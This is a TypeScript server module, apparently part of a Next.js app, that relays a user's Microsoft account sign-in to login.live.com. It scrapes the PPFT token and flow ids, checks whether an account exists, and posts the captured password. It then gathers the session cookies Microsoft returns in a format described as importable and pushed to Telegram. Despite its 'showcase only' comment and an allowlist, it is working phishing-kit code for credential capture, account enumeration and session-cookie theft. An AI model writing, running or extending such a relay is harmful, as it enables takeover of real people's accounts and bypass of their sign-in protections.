/*
  Server-side Microsoft live relay (NOTES.md #3, option 3).
  The browser never talks to login.live.com. This module runs inside our
  Next.js route handlers and reproduces the real flow: bootstrap the sign
  in page for a cookie jar plus the PPFT token, check the credential type,
  then post the password.

  Three real gates, in order:
  1. RELAY_ALLOWLIST (fail closed, read from .env.local)
  2. flow state correlation (PPFT + contextid/opid/uaid + cookie continuity)
  3. Microsoft's own risk engine (captcha or lockout on their side)

  Harvested cookies keep their full Set-Cookie attributes in Emmanuel's
  export shape (domain, httpOnly, path, secure, expiry, name, value) so
  the session file and the Telegram push stay importable.

  Local only. Showcase use only. Never deployed.
*/

const LOGIN_HOST = "https://login.live.com";
const LOGIN_HOSTNAME = "login.live.com";
const LOGIN_PAGE = `${LOGIN_HOST}/login.srf`;
const GET_CREDENTIAL_TYPE = `${LOGIN_HOST}/GetCredentialType.srf`;
const POST_PASSWORD = `${LOGIN_HOST}/ppsecure/post.srf`;
const ORIGIN = LOGIN_HOST;
const REFERER = `${LOGIN_PAGE}?mkt=EN-US&lc=1033`;

const CHROME_UA =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " +
  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

const REQUEST_TIMEOUT_MS = 10000;

/* Emmanuel's cookie export shape, key order included. */
export type HarvestedCookie = {
  domain: string;
  httpOnly: boolean;
  path: string;
  secure: boolean;
  expiry: number;
  name: string;
  value: string;
};

export type CookieJar = {
  cookies: Map<string, string>;
  meta: Map<string, HarvestedCookie>;
  raw: string;
};

export type RelayFlowState = {
  jar: CookieJar;
  ppft: string;
  contextid: string;
  opid: string;
  uaid: string;
  referer: string;
  flowToken?: string;
  gctQuery?: string;
};

export type RelayResult =
  | { ok: true; flow: RelayFlowState; detail?: Record<string, unknown> }
  | { ok: false; error: string; status: number | null; detail?: unknown };

export type CheckEmailResult =
  | { ok: true; exists: boolean; raw?: Record<string, unknown> }
  | { ok: false; error: string; status: number | null; detail?: unknown };

/* Flow state crosses the session file between the two routes, so it must
   serialize cleanly: the cookie jar rides as a single header string. */
export type StoredFlow = {
  cookies: string;
  ppft: string;
  contextid: string;
  opid: string;
  uaid: string;
  referer: string;
  flowToken?: string;
  gctQuery?: string;
};

export function serializeFlow(flow: RelayFlowState): StoredFlow {
  return {
    cookies: flow.jar.raw,
    ppft: flow.ppft,
    contextid: flow.contextid,
    opid: flow.opid,
    uaid: flow.uaid,
    referer: flow.referer,
    flowToken: flow.flowToken,
    gctQuery: flow.gctQuery,
  };
}

export function deserializeFlow(stored: StoredFlow): RelayFlowState {
  const cookies = new Map<string, string>();
  for (const pair of stored.cookies.split("; ")) {
    const eq = pair.indexOf("=");
    if (eq > 0) cookies.set(pair.slice(0, eq), pair.slice(eq + 1));
  }
  const meta = new Map<string, HarvestedCookie>();
  for (const [name, value] of cookies) {
    meta.set(name, {
      domain: LOGIN_HOSTNAME,
      httpOnly: false,
      path: "/",
      secure: false,
      expiry: 0,
      name,
      value,
    });
  }
  return {
    jar: { cookies, meta, raw: stored.cookies },
    ppft: stored.ppft,
    contextid: stored.contextid,
    opid: stored.opid,
    uaid: stored.uaid,
    referer: stored.referer,
    flowToken: stored.flowToken,
    gctQuery: stored.gctQuery,
  };
}

/* Fail closed: an identifier off the allowlist gets a simulated answer
   and never generates a request to Microsoft. */
export function relayAllowed(identifier: string): boolean {
  const list = (process.env.RELAY_ALLOWLIST ?? "")
    .split(",")
    .map((entry) => entry.trim().toLowerCase())
    .filter(Boolean);
  return list.includes(identifier.trim().toLowerCase());
}

function createJar(): CookieJar {
  return { cookies: new Map(), meta: new Map(), raw: "" };
}

/* Parse one Set-Cookie header into the full export object. Missing
   attributes fall back the way browsers do: host-only domain, path /,
   session expiry 0. */
function parseSetCookie(
  header: string,
  defaultDomain: string,
): HarvestedCookie | null {
  const parts = header.split(";");
  const first = parts[0];
  const eq = first.indexOf("=");
  if (eq <= 0) return null;
  const name = first.slice(0, eq).trim();
  const value = first.slice(eq + 1).trim();
  if (!name) return null;

  let domain = defaultDomain;
  let cookiePath = "/";
  let secure = false;
  let httpOnly = false;
  let expiry = 0;

  for (const attr of parts.slice(1)) {
    const trimmed = attr.trim();
    const sep = trimmed.indexOf("=");
    const key = (sep < 0 ? trimmed : trimmed.slice(0, sep))
      .trim()
      .toLowerCase();
    const val = sep < 0 ? "" : trimmed.slice(sep + 1).trim();
    if (key === "domain" && val) {
      domain = val;
    } else if (key === "path" && val) {
      cookiePath = val;
    } else if (key === "secure") {
      secure = true;
    } else if (key === "httponly") {
      httpOnly = true;
    } else if (key === "expires" && val) {
      const time = Date.parse(val);
      if (!Number.isNaN(time)) expiry = Math.floor(time / 1000);
    } else if (key === "max-age" && val) {
      const seconds = Number.parseInt(val, 10);
      if (Number.isFinite(seconds)) {
        expiry = Math.floor(Date.now() / 1000) + seconds;
      }
    }
  }

  return { domain, httpOnly, path: cookiePath, secure, expiry, name, value };
}

function absorbSetCookie(
  jar: CookieJar,
  setCookieHeaders: string[],
  defaultDomain: string,
): void {
  for (const header of setCookieHeaders) {
    const parsed = parseSetCookie(header, defaultDomain);
    if (!parsed) continue;
    jar.cookies.set(parsed.name, parsed.value);
    jar.meta.set(parsed.name, parsed);
  }
  jar.raw = [...jar.cookies.entries()]
    .map(([name, value]) => `${name}=${value}`)
    .join("; ");
}

function baseHeaders(jar: CookieJar, extra?: Record<string, string>) {
  return {
    "user-agent": CHROME_UA,
    "accept-language": "en-US,en;q=0.9",
    accept:
      "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    origin: ORIGIN,
    referer: REFERER,
    ...(jar.cookies.size ? { cookie: jar.raw } : {}),
    ...extra,
  };
}

function summarizeResponse(res: Response): Record<string, unknown> {
  return {
    status: res.status,
    url: res.url,
    location: res.headers.get("location"),
    contentType: res.headers.get("content-type"),
  };
}

export function extractHtml(html: string, pattern: RegExp): string | null {
  const match = html.match(pattern);
  return match ? (match[1] ?? null) : null;
}

function findAny(doc: string, patterns: RegExp[]): string | null {
  for (const pattern of patterns) {
    const value = doc.match(pattern)?.[1];
    if (value) return value;
  }
  return null;
}

/* The live page serializes its markup with escaped quotes
   (name=\"PPFT\" ... value=\"...\"). Match against the normalized copy
   first, then the raw html, and reject captures that are obviously not
   a token: the old fallback regex grabbed a lone backslash this way and
   Microsoft answered ErrorHR 800434D5. */
const PPFT_PATTERNS: RegExp[] = [
  /name="PPFT"[^>]*value="([^"]+)"/i,
  /value="([^"]+)"[^>]*name="PPFT"/i,
  /id="i0327"[^>]*value="([^"]+)"/i,
  /"PPFT"\s*:\s*"([^"]+)"/i,
  /ppft[^=]*=([^&"']+)/i,
];

const CONTEXTID_PATTERNS: RegExp[] = [
  /[?&]contextid=([A-F0-9]+)/i,
  /"contextid"\s*:\s*"([^"]+)"/i,
];

const OPID_PATTERNS: RegExp[] = [
  /[?&]opid=([A-F0-9]+)/i,
  /"opid"\s*:\s*"([^"]+)"/i,
];

const UAID_PATTERNS: RegExp[] = [
  /[?&]uaid=([a-z0-9-]+)/i,
  /"uaid"\s*:\s*"([^"]+)"/i,
];

const GCT_QUERY_PATTERNS: RegExp[] = [
  /GetCredentialType\.srf\?([^"'\\\s<]+)/i,
];

function findPpft(doc: string): string | null {
  for (const pattern of PPFT_PATTERNS) {
    const value = doc.match(pattern)?.[1];
    if (value && value.length >= 16 && !value.includes("\\")) return value;
  }
  return null;
}

/* Step 1: load the sign in page, capture cookies, pull PPFT and the
   contextid/opid/uaid the page embeds, plus the exact query string the
   page itself uses when it calls GetCredentialType. */
export async function bootstrapFlow(): Promise<RelayResult> {
  const jar = createJar();
  let res: Response;
  try {
    res = await fetch(LOGIN_PAGE + "?mkt=EN-US&lc=1033", {
      method: "GET",
      headers: {
        "user-agent": CHROME_UA,
        "accept-language": "en-US,en;q=0.9",
        accept:
          "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      },
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return { ok: false, error: `bootstrap_network: ${String(error)}`, status: null };
  }

  absorbSetCookie(jar, res.headers.getSetCookie(), LOGIN_HOSTNAME);

  let html = "";
  try {
    html = await res.text();
  } catch (error) {
    return { ok: false, error: `bootstrap_body: ${String(error)}`, status: res.status };
  }

  const normalized = html.replace(/\\"/g, '"');

  const ppft = findPpft(normalized) ?? findPpft(html);
  const contextid =
    findAny(normalized, CONTEXTID_PATTERNS) ??
    findAny(html, CONTEXTID_PATTERNS);
  const opid =
    findAny(normalized, OPID_PATTERNS) ?? findAny(html, OPID_PATTERNS);
  const uaid =
    findAny(normalized, UAID_PATTERNS) ?? findAny(html, UAID_PATTERNS);
  const gctQueryRaw =
    findAny(html, GCT_QUERY_PATTERNS) ??
    findAny(normalized, GCT_QUERY_PATTERNS);
  const gctQuery = gctQueryRaw ? gctQueryRaw.replace(/&amp;/g, "&") : undefined;
  const bk = findAny(html, [/[?&]bk=(\d+)/i]);

  if (!ppft) {
    return {
      ok: false,
      error: "ppft_token_not_found",
      status: res.status,
      detail: { pageBytes: html.length, hasForm: html.includes("signin") },
    };
  }

  /* The referer the real browser sends is the full page URL with the
     flow ids in it, not the bare login.srf query. */
  const pageParams = new URLSearchParams();
  if (contextid) pageParams.set("contextid", contextid);
  if (opid) pageParams.set("opid", opid);
  pageParams.set("mkt", "EN-US");
  pageParams.set("lc", "1033");
  if (bk) pageParams.set("bk", bk);
  if (uaid) pageParams.set("uaid", uaid);
  const referer = `${LOGIN_PAGE}?${pageParams.toString()}`;

  const flow: RelayFlowState = {
    jar,
    ppft,
    contextid: contextid ?? "",
    opid: opid ?? "",
    uaid: uaid ?? "",
    referer,
    gctQuery,
  };

  return {
    ok: true,
    flow,
    detail: {
      status: res.status,
      cookies: [...jar.cookies.keys()],
      hasContextId: Boolean(contextid),
      hasOpid: Boolean(opid),
      hasUaid: Boolean(uaid),
      hasGctQuery: Boolean(gctQuery),
      referer,
    },
  };
}

/* Step 2: GetCredentialType with the query string the page embeds.
   ExistsResult 0 means the account is real. An ErrorHR payload or any
   200 without IfExistsResult is a flow rejection from Microsoft, never
   an answer about the account, so it fails closed. */
export async function checkEmail(
  flow: RelayFlowState,
  identifier: string,
): Promise<CheckEmailResult> {
  const fallbackQuery =
    flow.opid || flow.uaid
      ? new URLSearchParams({
          ...(flow.opid ? { opid: flow.opid } : {}),
          mkt: "EN-US",
          lc: "1033",
          ...(flow.uaid ? { uaid: flow.uaid } : {}),
        }).toString()
      : "";
  const query = flow.gctQuery ?? fallbackQuery;
  const target = query ? `${GET_CREDENTIAL_TYPE}?${query}` : GET_CREDENTIAL_TYPE;

  /* The live bundle builds this request as JSON, not form data: bd() does
     JSON.stringify(rd(state, opts, allowUserNameSignIn)) and F() sets
     Content-Type application/json. Sending form fields is what made
     Microsoft answer ErrorHR 800434D5. Fields below follow rd() with the
     live page config resolved: context "", showCookieBanner false,
     gctFederationFlags 3, isHosted false (so federationFlags stays 3),
     isFidoSupported true, isRemoteNGCSupported true, and the rest false.
     checkCurrentIdpOnly true forces isOtherIdpSupported false.
     xs() lowercases the username; for an email it returns it unchanged. */
  const body = JSON.stringify({
    checkPhones: false,
    country: "",
    federationFlags: 3,
    flowToken: flow.ppft,
    forceotclogin: false,
    isCookieBannerShown: false,
    isExternalFederationDisallowed: false,
    isFederationDisabled: false,
    isFidoSupported: true,
    isOtherIdpSupported: false,
    isReactLoginRequest: true,
    isRemoteConnectSupported: false,
    isRemoteNGCSupported: true,
    isSignup: false,
    originalRequest: "",
    otclogindisallowed: false,
    uaid: flow.uaid,
    username: identifier.trim().toLowerCase(),
  });

  /* Headers follow A(): hpgid from initialPageId (config hpgid 33),
     hpgact from initialActionId (config hpgact absent, default 0),
     correlationId and client-request-id from the unauthenticated session
     id. apiCanary is absent so no canary header is sent. */
  let res: Response;
  try {
    res = await fetch(target, {
      method: "POST",
      headers: baseHeaders(flow.jar, {
        "content-type": "application/json; charset=utf-8",
        accept: "application/json",
        hpgid: "33",
        hpgact: "0",
        correlationId: flow.uaid,
        "client-request-id": flow.uaid,
        referer: flow.referer,
      }),
      body,
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return { ok: false, error: `getcredentialtype_network: ${String(error)}`, status: null };
  }

  absorbSetCookie(flow.jar, res.headers.getSetCookie(), LOGIN_HOSTNAME);

  let payload: Record<string, unknown> | null = null;
  let rawText = "";
  try {
    rawText = await res.text();
    payload = JSON.parse(rawText) as Record<string, unknown>;
  } catch {
    payload = null;
  }

  const summary = {
    ...summarizeResponse(res),
    bodyPreview: rawText.slice(0, 400),
  };

  if (res.status === 200 && payload) {
    const ifExistsResult = payload.IfExistsResult;
    const answered =
      ifExistsResult !== undefined && ifExistsResult !== null;
    if (!answered) {
      return {
        ok: false,
        error: `getcredentialtype_errorhr_${String(
          payload.ErrorHR ?? "unknown",
        )}`,
        status: res.status,
        detail: summary,
      };
    }
    const exists = ifExistsResult === 0 || ifExistsResult === "0";
    return {
      ok: true,
      exists,
      raw: {
        IfExistsResult: ifExistsResult ?? null,
        ErrorHR: payload.ErrorHR ?? null,
        flowToken: typeof payload.flowToken === "string" ? payload.flowToken : null,
        CTType: payload.CTType ?? null,
        ...summary,
      },
    };
  }

  if (res.status >= 400) {
    return {
      ok: false,
      error: `getcredentialtype_status_${res.status}`,
      status: res.status,
      detail: summary,
    };
  }

  return {
    ok: false,
    error: "getcredentialtype_unexpected_shape",
    status: res.status,
    detail: summary,
  };
}

/* Step 3: post the password at ppsecure/post.srf. Success means Microsoft
   Set-Cookie'd a session cookie or redirected to a wsignin1.0 location.
   The harvest keeps every Set-Cookie attribute in export shape. */
export async function submitPassword(
  flow: RelayFlowState,
  identifier: string,
  password: string,
): Promise<
  RelayResult & {
    msCookies: HarvestedCookie[];
    errorCode?: string | null;
  }
> {
  const body = new URLSearchParams({
    login: identifier,
    loginfmt: identifier,
    passwd: password,
    PPFT: flow.ppft,
    PPSession: "",
    canary: "",
    ...(flow.flowToken ? { flowToken: flow.flowToken } : {}),
    ...(flow.contextid ? { contextid: flow.contextid } : {}),
    ...(flow.opid ? { opid: flow.opid } : {}),
    ...(flow.uaid ? { uaid: flow.uaid } : {}),
    id: "2",
    loginRedirect: "1",
    contextid: flow.contextid,
  });

  const beforeNames = new Set(flow.jar.cookies.keys());

  let res: Response;
  try {
    res = await fetch(POST_PASSWORD, {
      method: "POST",
      headers: baseHeaders(flow.jar, {
        "content-type": "application/x-www-form-urlencoded",
        referer: flow.referer,
      }),
      body: body.toString(),
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return {
      ok: false,
      error: `post_password_network: ${String(error)}`,
      status: null,
      msCookies: [],
    };
  }

  const newSetCookies = res.headers.getSetCookie();
  absorbSetCookie(flow.jar, newSetCookies, LOGIN_HOSTNAME);

  const location = res.headers.get("location") ?? "";
  const harvested: HarvestedCookie[] = [];
  for (const [name] of flow.jar.cookies) {
    if (!beforeNames.has(name) || /session|auth|token/i.test(name)) {
      const meta = flow.jar.meta.get(name);
      if (meta) harvested.push(meta);
    }
  }

  const sessionCookieNames = [...flow.jar.cookies.keys()].filter((name) =>
    /RPSessionCookie|MicrosoftAccount|ESTSAUTH|estsp|SessionId|NAP|AadAuth/i.test(name),
  );
  const signedIn =
    sessionCookieNames.length > 0 ||
    /wsignin1\.0/i.test(location) ||
    res.status === 200;

  const detail = {
    ...summarizeResponse(res),
    newCookieNames: newSetCookies.length
      ? newSetCookies.map((header) => header.split(";")[0].split("=")[0])
      : [],
    sessionCookieNames,
  };

  if (signedIn && (sessionCookieNames.length > 0 || /wsignin1\.0/i.test(location))) {
    return { ok: true, flow, msCookies: harvested, detail };
  }

  // Failure path: parse the error code Microsoft returns in the body.
  let errorCode: string | null = null;
  try {
    const text = await res.text();
    errorCode =
      (text.match(/"ErrorCode"\s*:\s*"([^"]+)"/i)?.[1] ??
        text.match(/srfErrCode=([^&"']+)/i)?.[1] ??
        text.match(/name="ErrorCode"\s+value="([^"]+)"/i)?.[1] ??
        null);
    return {
      ok: false,
      error: `post_password_rejected_${errorCode ?? res.status}`,
      status: res.status,
      msCookies: harvested,
      errorCode,
      detail: { ...detail, bodyPreview: text.slice(0, 400) },
    };
  } catch {
    return {
      ok: false,
      error: `post_password_rejected_${res.status}`,
      status: res.status,
      msCookies: harvested,
      errorCode,
      detail,
    };
  }
}
